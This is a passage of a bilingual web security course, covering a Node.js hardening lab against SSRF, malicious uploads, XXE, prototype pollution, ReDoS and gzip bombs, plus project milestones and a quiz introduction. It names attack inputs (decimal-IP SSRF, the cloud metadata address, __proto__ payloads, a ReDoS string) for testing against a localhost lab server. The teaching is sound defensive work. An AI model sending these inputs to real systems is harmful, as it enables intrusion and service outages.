  <li><strong>Câu 3: &ldquo;Làm sao chỉ một yêu cầu HTTP nặng 30 byte lại đánh sập được API Node.js dù phía trước đã bật giới hạn tốc độ (rate limit) theo IP?&rdquo;</strong><br><em>Trả lời ngắn:</em> Nhờ DoS bất đối xứng ở tầng ứng dụng — điển hình là <strong>ReDoS</strong> (regex quay lui làm nghẽn cứng luồng Event Loop đơn của Node.js nhiều giây cho mỗi request), <strong>bom giải nén gzip</strong> tí hon bung tràn heap RAM, hoặc <strong>JSON lồng cực sâu</strong> làm tràn ngăn xếp gọi hàm (call stack) ở các hàm đệ quy xử lý sau <code>JSON.parse</code> (như deep-merge, validator, clone — hay ở bộ phân tích đệ quy như Jackson bản cũ) và gây <code>RangeError</code>/ngốn RAM. Chỉ 1 request/giây đã lọt dưới ngưỡng rate limit mà vẫn treo cứng mọi người dùng khác; phải loại bỏ regex quay lui, giới hạn byte stream trước/sau giải nén, quét giới hạn độ sâu JSON trước khi parse và kẹp trần phân trang.</li>
</ul>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p>Chỉ nên mở tệp <code>chay/sec-6-5-lab/02-loi-giai-va-chuan.mjs</code> sau khi bạn đã tự viết thử <code>my-fix.mjs</code>. Dưới đây là bản đồ 4 phần của lời giải chuẩn:</p>
<ul>
  <li><strong>Trụ cột 1 (<code>isBlockedIp</code> &amp; <code>safeFetchPreview</code>):</strong> Đổi IPv4 sang số nguyên không dấu 32-bit bằng <code>&gt;&gt;&gt; 0</code> đối chiếu 11 dải CIDR cấm, giải mã cả dạng chấm lẫn dạng hex của IPv4-mapped IPv6 và NAT64, áp danh sách trắng tên miền chính xác, kiểm toàn bộ IP DNS, ghim <code>ips[0]</code> vào <code>transport</code> và chặn chuyển hướng <code>3xx</code>.</li>
  <li><strong>Trụ cột 2 (<code>detectRealFileType</code>, <code>safePresignContentType</code>, <code>createHardenedStorage</code>):</strong> Kiểm magic bytes nhị phân, phát hiện riêng ZIP để từ chối rõ ràng, đọc chiều rộng/cao PNG <code>IHDR</code> bằng <code>readUInt32BE</code>, sinh khoá UUID bỏ tên tệp client, hạ kiểu chủ động HTML/SVG/JS/XML, kiểm tiền tố chủ sở hữu <code>uploads/&lt;callerId&gt;/</code> ở <code>/complete</code> và xoá ngay object quá cỡ.</li>
  <li><strong>Trụ cột 3 (<code>parseScheduleXmlSafe</code>, <code>safeDeepMerge</code>, <code>verifySignedState</code>):</strong> Chặn <code>DOCTYPE</code>/<code>ENTITY</code> ngay cửa vào, chặn <code>__proto__</code>/<code>constructor</code>/<code>prototype</code> kết hợp <code>Object.create(null)</code>, và kiểm chữ ký HMAC-SHA256 thời gian hằng số bằng <code>crypto.timingSafeEqual</code> trước <code>JSON.parse</code>.</li>
  <li><strong>Trụ cột 4 (<code>validateTagSafe</code>, <code>checkJsonDepthIterative</code>, <code>gunzipBounded</code>, <code>listRoomsSafe</code>):</strong> Regex tuyến tính + trần 64 ký tự, cắt luồng giải nén gzip tại mốc 16 KB, bộ quét độ sâu JSON bằng vòng lặp biết bỏ qua chuỗi, kẹp phân trang <code>[1..50]</code> và lọc bằng <code>Set</code>.</li>
</ul>

<pre><code class="language-javascript">// Trich nguyen van ham gunzipBounded tu chay/sec-6-5-lab/02-loi-giai-va-chuan.mjs (chay that tren may ban)
export function gunzipBounded(gzipBuf, maxBytes = MAX_JSON_BYTES) {
  return new Promise((resolve, reject) =&gt; {
    const input = Readable.from([gzipBuf]);
    const gunzip = zlib.createGunzip();
    const chunks = [];
    let total = 0;
    let settled = false;

    const fail = (err) =&gt; {
      if (settled) return;
      settled = true;
      input.destroy();
      gunzip.destroy();
      reject(err);
    };

    gunzip.on(&apos;data&apos;, (chunk) =&gt; {
      total += chunk.length;
      if (total &gt; maxBytes) {
        fail(new Error(&apos;ERR_DECOMPRESSED_TOO_LARGE&apos;));
        return;
      }
      chunks.push(chunk);
    });
    gunzip.on(&apos;error&apos;, fail);
    gunzip.on(&apos;end&apos;, () =&gt; {
      if (settled) return;
      settled = true;
      resolve(Buffer.concat(chunks));
    });

    input.pipe(gunzip);
  });
}</code></pre>

<p>Chạy trực tiếp lời giải tham khảo để xác nhận cả 4 trụ cột chặn sạch mọi mũi tấn công trong khi yêu cầu hợp lệ chạy mượt và nhanh:</p>

<pre><code class="language-bash">node chay/sec-6-5-lab/02-loi-giai-va-chuan.mjs</code></pre>

<div class="out">=== LAB 6 LOI GIAI CHUAN — KIEM CHUNG NHANH ===
SSRF: decimal=403/SSRF_DIRECT_IP_FORBIDDEN | allowlist=200/ok-via-93.184.216.34
Upload: svg=415/UNSUPPORTED_MAGIC_BYTES | keyNotOwned=403/KEY_NOT_OWNED | orphanDeleted=true
Parsing: xxe=400/ERR_XML_DTD_FORBIDDEN | proto=ERR_PROTOTYPE_POLLUTION_BLOCKED | polluted=undefined
DoS: redosOk=false (0.04ms) | gzipBomb=413/ERR_DECOMPRESSED_TOO_LARGE</div>

<p>Tiếp theo, chạy bộ test chấm điểm 10/10 trên lời giải chuẩn (hoặc trên tệp <code>my-fix.mjs</code> của bạn sau khi đổi dòng 21 trong <code>03-bo-test-cham-diem.mjs</code>):</p>

<pre><code class="language-bash">node --test chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code></pre>

<div class="out">✔ Test #1 (1.0d) — Chan giao thuc la, IP noi bo/metadata/CGNAT/ULA/IPv6-mapped &amp; IP bien the (6.5605ms)
✔ Test #2 (1.0d) — Chan 302 Open Redirect, kiem DNS all:true, ghim IP chong DNS Rebinding (5.66ms)
✔ Test #3 (1.0d) — Kiem Magic Bytes that, chan SVG/HTML/ZIP gia dang &amp; loai bo Path Traversal bang UUID key (8.405458ms)
✔ Test #4 (1.0d) — Chan bom diem anh PNG (Pixel Flood), kiem byte thuc &amp; ha kieu chu dong trong presign (0.514875ms)
✔ Test #5 (1.0d) — Presign /complete kiem chu so huu (403 KEY_NOT_OWNED) va xoa ngay object qua co (0.13875ms)
✔ Test #6 (1.0d) — Chan XXE &amp; XML Bomb (DOCTYPE/ENTITY) va phan tich sach XML lich phong hop le (0.168167ms)
✔ Test #7 (1.0d) — Chan Prototype Pollution (__proto__ &amp; constructor.prototype) va xac minh trang thai ky HMAC (27.546083ms)
✔ Test #8 (1.0d) — Chan ReDoS bang regex tuyen tinh + tran do dai (xu ly nhanh &lt; 5ms) (1.113125ms)
✔ Test #9 (1.0d) — Ngat som bom giai nen Gzip (413) &amp; chan JSON long sau khong de quy (400) (15.17825ms)
✔ Test #10 (1.0d) — Kep tran phan trang [1..50], chan mang loc qua lon &amp; tra cuu Set O(n+m) (0.655208ms)
ℹ tests 10
ℹ suites 0
ℹ pass 10
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 233.352167</div>

<h3>🚀 Thử thách thêm (dành cho bạn muốn đi sâu hơn)</h3>
<ol>
  <li><strong>Bắn <code>curl</code> trực tiếp vào máy chủ HTTP cục bộ trên máy cá nhân:</strong> Chạy máy chủ tuỳ chọn <code>node chay/sec-6-5-lab/04-server-http-cuc-bo.mjs</code> (chỉ nghe trên <code>127.0.0.1:18566</code>), mở terminal thứ hai và gửi thử yêu cầu thật vào <code>POST /api/preview-url</code> (IP thập phân), <code>POST /api/import/xml</code> (XXE), <code>POST /api/preferences</code> (<code>__proto__</code>) và <code>GET /api/rooms/search?tag=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!</code>. Xong việc bấm <code>Ctrl+C</code> để tắt server.</li>
  <li><strong>Thêm kiểm soát bom điểm ảnh cho JPEG (dấu mốc <code>SOF0</code> / <code>SOF2</code>):</strong> Hiện tại <code>createHardenedStorage</code> kiểm kích thước ảnh PNG từ khối <code>IHDR</code>. Hãy mở rộng nó quét thêm khung JPEG tìm dấu <code>0xFF 0xC0</code> (baseline) hoặc <code>0xFF 0xC2</code> (progressive), đọc chiều cao tại offset +5 và chiều rộng tại offset +7 (16-bit Big-Endian), chặn ảnh JPEG vượt 25 megapixel và viết thêm Test #11 để chứng minh.</li>
  <li><strong>Thử cờ bảo vệ sẵn <code>--disable-proto=throw</code> của Node.js:</strong> Chạy thử một đoạn lệnh với <code>node --disable-proto=throw</code> đụng vào <code>obj.__proto__</code> để thấy runtime tự cứng hoá mã cũ ra sao — đồng thời kiểm chứng vì sao đường <code>constructor.prototype</code> vẫn bắt buộc cần <code>safeDeepMerge</code>.</li>
</ol>

<h3>🛠 Mốc dự án 6 — Pháo đài Nhập liệu Phía Máy chủ cho dự án xuyên suốt của bạn</h3>
<p>Giờ hãy áp cả 4 trụ cột Chương 6 trực tiếp vào đề tài dự án xuyên suốt bạn đã đăng ký ở <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a> và <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a>. Bạn sẽ dựng <strong>Pháo đài Nhập liệu Phía Máy chủ</strong> 4 tầng ngay trong kho mã của mình, tiếp nối Mốc 1–5.</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng 1 · Cổng gọi ra ngoài chống SSRF</span><span class="lz-v">Bọc mọi lời gọi HTTP từ backend (webhook, xem trước link, nhập từ URL, callback thanh toán) qua hàm <code>safeFetch</code> tập trung: danh sách trắng chính xác hoặc kiểm đủ CIDR + DNS <code>all:true</code> + ghim IP + tắt redirect + trần byte phản hồi + timeout chặt.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 2 · Tải file an toàn &amp; sở hữu R2/S3</span><span class="lz-v">Kiểm magic bytes thật và giới hạn pixel ảnh, tái mã hoá ảnh (hoặc hạ kiểu chủ động qua <code>safePresignContentType</code>), lưu bằng khoá UUID trên tên miền bucket không mang cookie, trả kèm <code>nosniff</code> + <code>attachment</code>, kiểm chủ sở hữu ở <code>/complete</code> và xoá ngay object quá cỡ.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 3 · Bộ phân tích sạch &amp; vệ sinh nguyên mẫu</span><span class="lz-v">Tắt DTD/thực thể XML, dùng <code>JSON_SCHEMA</code> / <code>SafeConstructor</code> cho YAML, loại bỏ gộp object/gán đường dẫn không an toàn (chặn <code>__proto__</code>, <code>constructor</code>, <code>prototype</code>), xác thực schema chặt (Zod / Bean Validation) và kiểm chữ ký HMAC bằng <code>timingSafeEqual</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 4 · Trần tài nguyên &amp; chống tự gây DoS</span><span class="lz-v">Rà sạch mọi regex có nguy cơ quay lui, đặt giới hạn kích thước body JSON theo tuyến (vd <code>64kb</code>, <code>inflate: false</code> nếu không có luồng chặn sớm), giới hạn độ sâu JSON, kẹp trần phân trang <code>limit</code> và mảng lọc, bật timeout HTTP/Nginx và khoá cả 4 tầng bằng test CI.</span></div>
</div>

<h4>Mốc dự án 6 nghĩa là gì với từng đề tài gợi ý</h4>
<table>
  <thead>
    <tr><th>#</th><th>Đề tài dự án xuyên suốt</th><th>Đầu ra gia cố cụ thể ở Mốc 6</th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><strong>LabFlow — API đặt phòng lab &amp; thiết bị trường học</strong></td><td>Chốt SSRF cho tính năng xem trước áp phích/tài liệu đối tác; kiểm magic bytes + trần pixel + UUID R2 cho báo cáo lab &amp; kiểm chủ <code>/complete</code>; nhập lịch XML tắt DTD &amp; gộp tuỳ chọn an toàn; regex lọc thẻ tuyến tính, nhận JSON có trần &amp; kẹp phân trang phòng.</td></tr>
    <tr><td>2</td><td><strong>MiniLMS — Web bán khoá học mini &amp; cổng nộp bài</strong></td><td>Danh sách trắng SSRF khi nhập ảnh bìa/video khoá học; kiểm magic bytes &amp; hạ bài nộp sinh viên về <code>application/octet-stream</code> + xoá object quá cỡ; phân tích metadata Markdown/JSON chống Prototype Pollution; kẹp phân trang danh sách khoá học/bài nộp &amp; tìm kiếm chống ReDoS.</td></tr>
    <tr><td>3</td><td><strong>CampusWallet — Ví điểm &amp; thanh toán thử căng-tin trường</strong></td><td>Danh sách trắng + ghim IP cho URL gửi webhook đối tác; kiểm magic bytes &amp; bom pixel cho ảnh hoá đơn; kiểm chữ ký HMAC bằng <code>timingSafeEqual</code> trước khi phân tích JSON callback; kẹp chặt <code>limit</code> lịch sử giao dịch &amp; trần kích thước body.</td></tr>
    <tr><td>4</td><td><strong>StudyHub — Mạng xã hội hỏi đáp &amp; ghi chú Markdown</strong></td><td>Bộ lấy link preview chặn IP nội bộ/metadata cloud và redirect; kiểm magic bytes ảnh đại diện/đính kèm + tái mã hoá ảnh + tên miền lưu trữ không cookie; gộp cài đặt người dùng an toàn; regex hashtag/mention tuyến tính &amp; chặn bom gzip/JSON lồng sâu.</td></tr>
    <tr><td>5</td><td><strong>ClinicDesk — Cổng đặt lịch phòng khám &amp; hồ sơ bệnh nhân</strong></td><td>Chặn SSRF khi đồng bộ kết quả xét nghiệm đối tác; kiểm magic bytes PDF/ảnh + kiểm đúng tiền tố bệnh nhân trên presigned upload hồ sơ; tắt DTD khi đọc XML/HL7 &amp; gộp dữ liệu an toàn; kẹp trần tìm kiếm bệnh nhân &amp; giới hạn độ sâu JSON.</td></tr>
    <tr><td>6</td><td><strong>TeamVault — Cổng chia sẻ tệp &amp; liên kết cho đồ án nhóm</strong></td><td>Khoá luồng &ldquo;nhập tệp từ URL&rdquo; chống SSRF; gom <code>safePresignContentType()</code> hạ HTML/SVG/JS/XML, chặn Zip Slip khi soi tệp nén, và ép <code>KEY_NOT_OWNED</code> + xoá tệp quá cỡ ở <code>/complete</code>; gộp quyền chia sẻ chống Prototype Pollution; chặn bom giải nén theo stream.</td></tr>
    <tr><td>7</td><td><strong>Đề tài tự chọn</strong></td><td>Áp đủ 4 tầng vào mọi lời gọi HTTP ra ngoài, tuyến tải file/presigned URL, bộ phân tích XML/YAML/JSON và các tuyến regex/body/phân trang của riêng bạn; ghi chú các điều chỉnh trong <code>README.md</code>.</td></tr>
  </tbody>
</table>

<div class="callout ok">
  <p><strong>🎯 Đạt khi (Checklist Mốc dự án 6):</strong></p>
  <ul>
    <li>Kho mã của bạn có các hàm bọc tập trung cho gọi HTTP ra ngoài (nếu có), tải file/kiểm sở hữu presign, phân tích an toàn và giới hạn body/regex/phân trang, kèm bộ test hồi quy CI phủ cả 4 trụ cột.</li>
    <li>Tệp <code>docs/milestone-6-ingestion-fortress.md</code> liệt kê toàn bộ điểm gọi mạng ra ngoài, đường tải file, bộ phân tích và regex/giới hạn body đã rà soát trong codebase, kèm output test trước/sau.</li>
    <li>Đẩy commit hoặc gắn tag (ví dụ <code>milestone-6-ingestion-fortress</code>) rồi nộp link repo + tag ở khung nộp bài bên dưới.</li>
  </ul>
</div>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li>Chạy <code>node chay/sec-6-5-lab/01-starter-lo-hong.mjs</code> và quan sát đủ 8 dòng kết quả tái hiện trọn vẹn 10 lỗ hổng Chương 6 trên bản khởi đầu.</li>
    <li>Tạo tệp <code>chay/sec-6-5-lab/my-fix.mjs</code> tự cài đặt đủ 12 hàm phòng thủ xuất ra cho 4 trụ cột.</li>
    <li>Sửa dòng 21 trong <code>chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code> để <code>import</code> từ <code>./my-fix.mjs</code> rồi chạy <code>node --test chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code> tới khi xanh trọn 10/10.</li>
    <li>Cố tình phá thử một chốt bảo vệ trong <code>02-loi-giai-va-chuan.mjs</code> — ví dụ tạm bỏ <code>&apos;constructor&apos;</code> khỏi <code>FORBIDDEN_PROTO_KEYS</code> hoặc bỏ dòng <code>objects.delete(cleanKey)</code> trong <code>completePresignedUpload</code> — chạy lại <code>node --test chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code> để tận mắt thấy đúng bài test đó báo đỏ ngay lập tức, rồi khôi phục lại.</li>
  </ol>
  <p><strong>Đạt khi:</strong> Lệnh <code>node --test chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code> in ra <code>tests 10</code>, <code>pass 10</code>, <code>fail 0</code> trên chính tệp <code>my-fix.mjs</code> bạn viết, và bạn đã tự chứng kiến việc gỡ một lớp phòng thủ khiến bộ test bắt lỗi ngay lập tức.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">SSRF (Server-Side Request Forgery — Giả mạo yêu cầu phía máy chủ)</span><span class="v">Lỗ hổng khiến kẻ tấn công lừa server tự gửi yêu cầu ra mạng nội bộ hoặc điểm truy cập metadata đám mây như 169.254.169.254.</span></div>
  <div class="kv"><span class="k">DNS Rebinding &amp; IP Pinning (Đổi hướng DNS tức thì &amp; Ghim IP)</span><span class="v">Kỹ thuật TOCTOU lật bản ghi DNS từ IP công khai sang IP nội bộ giữa hai bước kiểm tra và gọi mạng; chống bằng cách ghim thẳng IP đã duyệt vào socket.</span></div>
  <div class="kv"><span class="k">Magic Bytes (Chữ ký nhị phân đầu tệp)</span><span class="v">Chuỗi byte cố định ở đầu tệp (như 89 50 4E 47 cho PNG) dùng để xác định định dạng thật thay vì tin đuôi tệp hay Content-Type từ client.</span></div>
  <div class="kv"><span class="k">Pixel Flood (Bom điểm ảnh / Bom giải nén ảnh)</span><span class="v">Tệp ảnh nén dung lượng tí hon nhưng khai báo chiều rộng/cao khổng lồ (vd 20000&times;20000) làm cạn hàng gigabyte RAM khi giải mã.</span></div>
  <div class="kv"><span class="k">XXE (XML External Entity — Thực thể ngoài XML)</span><span class="v">Tấn công lợi dụng khai báo DTD/ENTITY trong XML để đọc tệp máy chủ, kích hoạt SSRF hoặc gây bom tràn bộ nhớ Billion Laughs.</span></div>
  <div class="kv"><span class="k">Prototype Pollution (Ô nhiễm nguyên mẫu)</span><span class="v">Lỗ hổng đặc trưng của JavaScript khi khoá do kẻ xấu kiểm soát (__proto__, constructor.prototype) bơm thuộc tính vào Object.prototype của toàn tiến trình.</span></div>
  <div class="kv"><span class="k">ReDoS (Regular Expression DoS — Từ chối dịch vụ bằng biểu thức chính quy)</span><span class="v">Hiện tượng quay lui hàm mũ trong bộ máy regex NFA gặp chuỗi gài bẫy, làm đóng băng Event Loop Node.js hoặc treo luồng xử lý chỉ với 1 request nhỏ.</span></div>
  <div class="kv"><span class="k">Bounded Stream Decompression (Giải nén luồng có trần)</span><span class="v">Đọc dữ liệu nén theo từng mảnh luồng (chunk) và huỷ ngay bằng mã 413 tại thời điểm số byte bung ra vượt ngưỡng cho phép.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Chương 6 bảo vệ trọn vẹn ranh giới nhập liệu phía máy chủ: gọi mạng ra ngoài (SSRF), tiếp nhận tệp (tải file lên), đọc dữ liệu cấu trúc (XML/YAML/JSON/nguyên mẫu) và khoá trần tài nguyên CPU/RAM/truy vấn (DoS).</li>
  <li>Danh sách đen so chuỗi không bao giờ chặn được SSRF: phải ép <code>https:</code>, danh sách trắng tên miền chính xác, kiểm đủ dải CIDR trên toàn bộ IP DNS, ghim IP chống DNS Rebinding và cấm tự động theo redirect.</li>
  <li>Tuyệt đối không tin tên tệp, đuôi tệp, <code>Content-Type</code> hay kích thước client khai: soi magic bytes và kích thước pixel, lưu bằng khoá UUID trên tên miền object storage tách biệt không cookie, hạ kiểu chủ động trong presign, kiểm chủ sở hữu và xoá ngay object quá cỡ.</li>
  <li>Tắt <code>DOCTYPE</code>/<code>ENTITY</code> XML ngay từ đầu, chặn <code>__proto__</code>/<code>constructor</code>/<code>prototype</code> kết hợp <code>Object.create(null)</code>, và xác minh chữ ký HMAC thời gian hằng số trước khi tin dữ liệu tuần tự hoá.</li>
  <li>Loại bỏ regex quay lui, ngắt sớm bom gzip trên luồng, quét độ sâu JSON bằng vòng lặp không đệ quy, và kẹp trần phân trang + mảng lọc kèm tra cứu <code>Set</code>.</li>
  <li>Khoá cả 4 trụ cột bằng bộ test hồi quy tự động để mọi lần thêm tính năng hay sửa mã sau này không thể âm thầm mở lại lỗ hổng Chương 6.</li>
</ul>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">Bản chuẩn OWASP 2025 ánh xạ các chủ đề Chương 6 vào A01 (Broken Access Control / SSRF), A02 (Security Misconfiguration / XXE), A06 (Insecure Design), A08 (Integrity / Deserialisation) và A10.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">OWASP SSRF Prevention Cheat Sheet</span><span class="lc-sub">Tài liệu chuẩn tách bạch danh sách trắng đích biết trước với URL bất kỳ, chống DNS Rebinding và cô lập mạng chiều đi.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">OWASP File Upload Cheat Sheet</span><span class="lc-sub">Hướng dẫn đầy đủ về magic bytes, tái mã hoá ảnh, đổi tên UUID, tên miền lưu trữ tách biệt và header tải về an toàn.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">OWASP XXE Prevention Cheat Sheet</span><span class="lc-sub">Cấu hình tắt DTD chuẩn cho Java DocumentBuilderFactory, parser XML trên Node.js và các định dạng ẩn chứa XML như SVG, OOXML.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">OWASP Deserialization Cheat Sheet</span><span class="lc-sub">Khuyến nghị dùng định dạng thuần dữ liệu, kiểm toàn vẹn HMAC, SnakeYAML SafeConstructor và Java ObjectInputFilter.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Denial_of_Service_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">OWASP Denial of Service Cheat Sheet</span><span class="lc-sub">Phòng thủ ReDoS, bom giải nén, JSON lồng sâu, phân trang không trần và cấu hình timeout chống Slowloris.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-6-6-quiz">
  <span class="lc-ico">📝</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 6.6 — Kiểm tra Chương 6 (8 câu tình huống)</span><span class="lc-sub">Tự kiểm phản xạ về SSRF, tải file an toàn, XXE, Prototype Pollution và tự gây DoS trước khi bước sang Chương 7 (Bí mật và cấu hình).</span></span>
</a>
<a class="link-card" href="/courses/object-storage">
  <span class="lc-ico">☁️</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: Object Storage (Cloudflare R2)</span><span class="lc-sub">Đi sâu vào URL ký sẵn (presigned URL), tách tên miền bucket, hạ kiểu tệp nguy hiểm, dọn rác quá cỡ và phân phối media an toàn.</span></span>
</a>
</div>
`,
    },
    {
      title: "6.6 — Chapter 6 quiz|||6.6 — Kiểm tra Chương 6",
      slug: "sec-6-6-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu hỏi tình huống thực tế kiểm tra toàn bộ Chương 6: chống SSRF (danh sách trắng, ghim IP, IMDSv2), tải file an toàn (magic bytes, Sharp, Presigned URL R2/S3, Zip Slip), phân tích an toàn (XXE, YAML, deserialisation, Prototype Pollution) và chống tự gây DoS (ReDoS, bom giải nén gzip, trần kích thước và phân trang).",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 6 · Lesson 6.6 · Quiz</span>
<h2>Check what stuck across SSRF, File Uploads, Dangerous Parsing, and Self-Inflicted DoS</h2>
<p class="lead">Eight realistic code-review, cloud-deployment, and incident-response scenarios covering all of Chapter 6 (Lessons 6.1 to 6.4 and Lab 6.5). You have 20 minutes — read every URL validator, upload pipeline, parser setting, and request limit like a backend engineer signing off a release before real student traffic hits production.</p>

<div class="callout ok">
<p><strong>Target score: 7/8 or higher.</strong> None of these questions ask for rote textbook definitions — each is a realistic student-project (SWP391) or internship (OJT) scenario testing whether you spot the exact bypass behind SSRF denylists (6.1), naive file upload checks (6.2), dangerous XML/YAML/JS parsing (6.3), and server-freezing DoS traps (6.4). Remember our lab ethics rule: only test SSRF, upload payloads, XXE/Prototype Pollution, or ReDoS against your own local <code>127.0.0.1</code> demo apps.</p>
</div>

<h3>Self-check before you start</h3>
<p>Before starting the timer, ask yourself these six quick questions — if any one feels fuzzy, review that lesson first:</p>
<ul>
<li>Can I explain why string denylists fail against alternate IP encodings, HTTP <code>302</code> redirects, and DNS Rebinding (<strong>TOCTOU</strong> — Time-of-Check to Time-of-Use: checked at step A, used at step B, changed in between), and how IP pinning + <code>{ all: true }</code> + disabling redirects close those gaps? — review <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>.</li>
<li>Can I explain why SSRF still matters on a student VPS running Docker Compose (and in Blind SSRF), what AWS IMDSv2 stops vs. does not stop, and why Java's <code>InetAddress.isSiteLocalAddress()</code> leaves critical IP ranges open? — review <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>.</li>
<li>Can I explain why checking <code>image/*</code> and magic bytes alone still fails against SVG XSS, <strong>polyglot</strong> images (a single file valid under two formats at once, e.g., GIF + HTML/JS), and pixel floods, and why re-encoding with Sharp + storing under UUID keys on a separate cookieless origin is required? — review <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>.</li>
<li>Can I harden Cloudflare R2 / AWS S3 Presigned URLs (downgrading active types before signing, verifying key ownership and real object size via <code>HeadObject</code> + <code>DeleteObject</code> on <code>/complete</code>) and stop Zip Slip (<code>CWE-22</code>)? — review <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>.</li>
<li>Can I explain why even a "JSON-only" API can suffer XXE via <code>.xlsx</code>/<code>.svg</code>, why regex cannot stop XXE or unsafe YAML/deserialisation, and how <code>constructor.prototype</code> bypasses a <code>__proto__</code>-only Prototype Pollution check? — review <a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Lesson 6.3</a>.</li>
<li>Can I explain why <code>Promise.race</code> + <code>setTimeout</code> cannot cancel a synchronous ReDoS regex (and why Java/Spring Boot still suffers ReDoS), and how chunked transfers, Gzip bombs, and unbounded <code>?limit=</code> bypass naive size checks? — review <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Lesson 6.4</a>.</li>
</ul>

<h3>Chapter 6 mental map in 30 seconds</h3>
<p>In <strong>OWASP Top 10:2025</strong> (and <strong>OWASP API Security Top 10:2023</strong>), Chapter 6 maps to five high-impact categories:</p>
<ul>
<li><strong>A01:2025 Broken Access Control</strong> (SSRF was merged here from <code>A10:2021</code>; also <code>API7:2023</code>): covers SSRF reaching internal services or cloud metadata, plus IDOR/BOLA on upload <code>/complete</code> keys and Zip Slip path escapes.</li>
<li><strong>A02:2025 Security Misconfiguration</strong> (formerly <code>A05:2021</code>): covers XML parsers leaving DTD/external entities enabled (XXE), serving uploaded active files inline on the main origin, and missing body/timeout caps.</li>
<li><strong>A06:2025 Insecure Design</strong> (formerly <code>A04:2021</code>): covers architectural trust mistakes — such as trusting client-controlled upload pipelines or letting arbitrary user URLs reach backend fetchers without isolation.</li>
<li><strong>OWASP <code>API4:2023</code> Unrestricted Resource Consumption</strong> &amp; <strong>A10:2025 Mishandling of Exceptional Conditions</strong> (new in 2025): ReDoS backtracking, Gzip decompression bombs, and unbounded <code>?limit=</code> pagination map primarily to <code>API4:2023</code> (letting a single request exhaust CPU, RAM, or DB I/O). By contrast, <code>A10:2025</code> means a system handles errors or abnormal conditions poorly — such as overload, timeouts, or oversized/malformed inputs — causing it to crash or fail open instead of rejecting cleanly (for example, failing to abort oversized streams with HTTP <code>413</code> or leaving broken state behind).</li>
<li><strong>A08:2025 Software or Data Integrity Failures</strong> (<code>A08:2021</code>): covers unsafe deserialisation (SnakeYAML 1.x, Java <code>ObjectInputStream</code>, Jackson <code>enableDefaultTyping()</code>) and unsigned client-side state.</li>
</ul>
<p><strong>Everyday analogy:</strong> think of Chapter 6 as four ways an outsider tricks your own staff inside the back office:</p>
<ul>
<li><strong>6.1 · SSRF:</strong> Slipping a note through the reception slot asking a badge-holding receptionist (your server) to walk into the restricted server room (<code>169.254.169.254</code>, <code>127.0.0.1</code>, <code>redis:6379</code>) and bring back secrets.</li>
<li><strong>6.2 · File Uploads:</strong> Airport luggage security — never trust the paper sticker on a suitcase (filename/MIME); X-ray the contents (magic bytes), repack into a clean container (Sharp re-encoding), and store checked bags in a separate locked warehouse (R2/S3 on a cookieless domain).</li>
<li><strong>6.3 · Dangerous Parsing:</strong> Handing a warehouse robot a delivery slip with hidden macro instructions (XXE, unsafe YAML/deserialisation), or letting a visitor scribble a new rule into the master company handbook (<code>Object.prototype</code>) that every employee obeys by default.</li>
<li><strong>6.4 · Self-Inflicted DoS:</strong> Freezing a single-cashier cafe (Node.js Event Loop) — or jamming all 200 tellers (Tomcat thread pool) — with one 30-character trick riddle (ReDoS), a tiny vacuum-packed foam pellet that expands 1,000x (Gzip bomb), or ordering every row in the archive (<code>?limit=999999</code>).</li>
</ul>

<div class="lz-flow">
  <div class="lz-step">
